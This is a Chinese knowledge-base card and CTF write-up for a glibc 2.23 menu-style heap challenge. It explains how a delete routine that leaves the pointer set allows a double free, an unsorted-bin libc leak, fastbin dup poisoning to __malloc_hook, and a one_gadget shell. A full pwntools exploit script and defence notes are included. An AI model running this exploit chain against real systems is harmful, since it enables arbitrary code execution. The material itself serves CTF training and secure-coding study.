---
id: binary-pwn-heap-fastbin-dup-malloc-hook-double-free-printerr-onegadget
title: glibc 2.23 菜单题 unsorted 泄 libc + fastbin dup 打 __malloc_hook：del 只清 flag 不空指针可重复 free，fd=malloc_hook-0x23 分配覆写 one_gadget 后连续 free 同块由 malloc_printerr 触发钩子
type: scenario
domain: binary
path: binary/pwn/heap
technique: fastbin-dup-malloc-hook-double-free-printerr-onegadget
tags:
- pwn
- heap
- fastbin-dup
- double-free
- malloc-hook
- onegadget
- unsorted-bin
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1395
  verified_at: '2026-12-19T20:39:07+08:00'
  notes: 已对照原文核对：del 只清标志不清指针可重复 free、clean 条件释放管理块、unsorted 泄 main_arena+88、fastbin dup 2→3→2、fd=__malloc_hook-0x23 写 one_gadget 0xf02a4、delete(0);delete(0) 经 malloc_printerr 触发钩子与 exp 一致；dedup 候选为不同链；无版本信息。
url: /docs/binary/pwn/heap/binary-pwn-heap-fastbin-dup-malloc-hook-double-free-printerr-onegadget/
draft: false
kb_aliases:
- del 只清 flag 重复 free
- fastbin dup 打 malloc_hook
- malloc_hook-0x23
- double free 触发 malloc_printerr
- unsorted bin 泄 main_arena+88
- one_gadget 0xf02a4
---

## 一句话结论

一个带 add/check/del/clean 的菜单堆题（glibc 2.23）里，每个条目是 0x28 的“管理块” `s`（`s[0]` 标志、`s[1]` 用户指针、`s[2]` 类型字符串）加用户块；`del` 只把 `s[0]=0` 再 `free(s[1])` 而**不清 `s[1]`**，也不从数组移除 `s`，因此可对同一条目连续 `del` 造成 double free（2→3→2 的 fastbin dup）；配合先 `del(0)+clean()` 再申请回 0x80 块、`show` 打印 unsorted bin 里的 `main_arena+88` 泄 libc，把 fd 改成 `__malloc_hook-0x23`，在 `__malloc_hook` 写入 one_gadget（例 `0xf02a4`），最后连续 `delete(0); delete(0)` 让第二次 double free 触发 `malloc_printerr` 间接触发 `__malloc_hook` 得 shell。

## 原理

- **数据结构**：`add()` 先 `s = malloc(0x28)` 并 `memset`，`scanf("%u", &size)` 后 `buf = malloc(size)`，`read(0, buf, size)` 读名字，`scanf("%23s", s + 16)` 读类型，`*s = 1`（在使用标志），把 `s` 放进全局 `animallist[]`（首个空槽）、`++animalcount`；`s[1] = buf`、`s[2..]` = 类型串（`s + 16`）。
- **check()**：遍历 `animallist[i]`，只有当 `*animallist[i] != 0` 时 `printf("%s", *(animallist[i]+1))` 与 `printf("%s", animallist[i]+16)`——标志为 0 就不打印，所以 `del` 后没法直接用 check 读 UAF 残留。
- **del()**：`**animallist[v1] = 0; free(*(*(animallist[v1]) + 1));`——只把管理块 `s` 的首 dword 置 0 并 free 用户块，**不清 `s[1]`、不清 `animallist[v1]`**；于是再 `del(v1)` 会再次 `free(s[1])`（同一用户块二次释放），这是本题 double-free 入口。
- **clean()**：遍历 `animallist[i]`，若 `animallist[i] && **animallist[i] == 0` 才 `free(animallist[i])` 并把槽置 NULL；即先把条目 del 再 clean 才会释放管理块。
- **libc 泄露**：`create(0x80,...)` 两次 → `delete(0)`（0x80 用户块进 unsorted bin，fd/bk=main_arena+88）→ `clean()`（释放 s0 的 0x28 管理块并清槽）→ `create(0x80, "\xff"*8, ...)`（管理块复用 s0，0x80 用户块从 unsorted bin 取回同地址）→ `show()` 打印该用户块：前 8 字节是刚才写入的 `\xff`*8，紧接着残留的 fd 即 `main_arena+88`，`recvuntil("\xff"*8)` 后再收 6 字节得 `leak`，`malloc_hook = leak - 0x58 - 0x10`，`libc_base = malloc_hook - __malloc_hook`。
- **fastbin dup**：再 `create(0x68)` 四次（管理块 0x28 + 用户块 0x68 的 fastbin 尺寸）；`delete(2); delete(3); delete(2)` 对 0x68 用户块做 2→3→2 的 fastbin dup（glibc 2.23 只查 fasttop，三连 freeing 可过）。
- **fd 投毒到 hook**：`create(0x68, p64(malloc_hook-0x23))` 第一次分配拿回块 2 并把 fd 写进其 data（即 fastbin 的 next）；再 `create(0x68, ...)` 拿块 3；再 `create(0x68, "ccc", ...)` 拿块 2；第四次 `create(0x68, "a"*0x13 + p64(one))` 分配到 `malloc_hook-0x23`（`*(fd+8)=*(malloc_hook-0x1b)` 读成 0x70~0x7f 量级能过 fastbin 的 size 校验），写 `0x13` 字节填充 + `p64(one)` 正好落在 `__malloc_hook`（`0xf02a4` 是本 libc 唯一可用 one_gadget）。
- **触发钩子**：最后 `delete(0); delete(0);` 对同一条目再 double free，`free()` 检测 “double free or corruption (fasttop)” 调 `malloc_printerr`，其路径间接触发 `__malloc_hook` → one_gadget 得 shell（无需再发起一次 malloc）。
- **为什么能成**：管理块与用户块分离 + del 不清指针导致可反复 free；`animallist` 的索引/限 0x63 不阻止重复编号；glibc 2.23 存在 `__malloc_hook` 且 fastbin 校验只有 fasttop；`__malloc_hook-0x23` 的假 size 字节天然可过；`malloc_printerr` 的间接调用路径把 hook 当作跳板。

## 触发条件

- glibc 2.23（无 tcache、`__malloc_hook` 存在）；64 位、No PIE、Partial RELRO（示例仅开 NX+Canary）。
- `del`/删除逻辑只置标志位不清指针、允许对同一编号重复删除；有 `add`（可指定 size 与内容）、`show`/打印、`clean` 等菜单。
- 管理块的大小与用户块大小可区分（本卡管理块 0x28、用户块 0x68/0x80），能先 unsorted 泄 libc。
- 目标 libc 的 one_gadget 约束在本场景成立（示例仅 `0xf02a4` 可用）。

## 利用步骤

1. `checksec`、反编译四个函数；确认 `del` 的 `free(s[1])` 后未清 `s[1]` 与 `animallist[v1]`、`clean` 仅在 `s[0]==0` 时 `free(s)`。
2. 泄 libc：`create(0x80,"a"*8,"x"*8)` ×2 → `delete(0)` → `clean()` → `create(0x80,"\xff"*8,"x"*0x10)` → `show()` → `recvuntil("\xff"*8)` 后 `recv(6)` 得 `leak`；`malloc_hook = leak-0x58-0x10; libc_base = malloc_hook-__malloc_hook; one = libc_base+0xf02a4; fd = malloc_hook-0x23`。
3. 建 4 个 0x68 块（编号 2~5）；`delete(2); delete(3); delete(2)` 造 fastbin dup（2→3→2）。
4. `create(0x68, p64(fd))`（回块 2，fd 写进其 data）→ `create(0x68, ...)`（块 3）→ `create(0x68, "ccc", ...)`（块 2）→ `create(0x68, b"a"*0x13 + p64(one))`（拿到 `malloc_hook-0x23`，把 one_gadget 写到 `__malloc_hook`）。
5. `delete(0); delete(0)` 触发 double free → `malloc_printerr` 间接跳 `__malloc_hook` → one_gadget 起 shell。

## PoC

按原文 exp 精简重写（编号/大小按原逻辑，占位 fresh 函数未执行）：

```python
from pwn import *
elf = ELF("./pwn"); libc = ELF("./libc-2.23.so")
p = process("./pwn")
def create(size, name, kind): ...   # mail: 1, size, name, kind
def show(): ...                     # mail: 2
def delete(i): ...                  # mail: 3, i
def clean(): ...                    # mail: 4

create(0x80, b"a"*8, b"x"*8); create(0x80, b"a"*8, b"x"*8)
delete(0); clean()
create(0x80, b"\xff"*8, b"x"*0x10)
show()
p.recvuntil(b"\xff"*8); leak = u64(p.recv(6).ljust(8, b"\x00"))
malloc_hook = leak - 0x58 - 0x10
libc_base = malloc_hook - libc.symbols["__malloc_hook"]
one = libc_base + 0xf02a4
fd = malloc_hook - 0x23

create(0x68, b"a"*0x30, b"a"*0x10)   # 2
create(0x68, b"b"*0x30, b"b"*0x10)   # 3
create(0x68, b"c"*0x30, b"c"*0x10)   # 4
create(0x68, b"d"*0x30, b"d"*0x10)   # 5
delete(2); delete(3); delete(2)      # fastbin dup: 2 -> 3 -> 2
create(0x68, p64(fd), b"c"*0x10)      # 回块 2，fd 写入 data
create(0x68, b"c"*0x30, b"c"*0x10)    # 块 3
create(0x68, b"ccc", b"c"*0x10)       # 块 2
create(0x68, b"a"*0x13 + p64(one), b"c"*0x10)  # malloc_hook-0x23 -> __malloc_hook=one
delete(0); delete(0)                  # double free -> malloc_printerr -> __malloc_hook -> shell
p.interactive()
```

## 变体与关联

- 同族卡：[[binary-pwn-heap-double-free-malloc-printerr-trigger-malloc-hook]]（“写完 one_gadget 后连续 free 同一块由 malloc_printerr 触发 __malloc_hook”的通用招）、[[binary-pwn-heap-glibc223-uaf-fastbin-dup-malloc-hook-realloc-onegadget]]、[[binary-pwn-heap-glibc223-uaf-fastbin-size-extend-unsorted-leak-malloc-hook]]、[[binary-pwn-heap-glibc223-top-relocate-freehook-system]]、[[binary-pwn-heap-weapon-fastbin-unsorted-smallbin-stdout-leak-mallochook-onegadget]]（同族另一题）。
- 关联：[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-freehook-onegadget]]（同版本的 unlink 路线）、[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]。
- 变体：fd 改 `__free_hook` 路线需拿到合适 one_gadget 或写 system；无 `clean` 可通过让管理块本身被复用；`malloc_hook-0x23` 可换 `-0x13`/其它使 `+8` 处读成 0x7f 的偏移；可改打 `_IO_list_all`/`__realloc_hook`。
- 边界：有 tcache（2.26+）时需先填满 tcache 才能回到 fastbin；2.27+ 加入 fastbin 完整性检查（key）使简单 double-free 失效；`__malloc_hook` 在 2.34 移除；无 show 则需另找泄露。

## 检测与防御

- 代码审计：删除函数必须“置空指针 + 从数组移除 + 防重复编号”；`free` 后设 `ptr=NULL`；`clean` 与 `del` 分离时注意标志位/指针不同步；限制同一编号重复操作。
- 加固：glibc 升级（tcache + fastbin key 校验）；Full RELRO/PIE 增加泄露难度；编译/运行时 hook 监控 `__malloc_hook` 非零。
- CTF 检测思路：调试时 `malloc_hook` 被写成 libc 内 `one_gadget` 附近地址、fastbin 链出现 `main_arena` 附近指针；`delete` 同一条目两次后进程进入 `malloc_printerr` 并发生 `__malloc_hook` 调用。
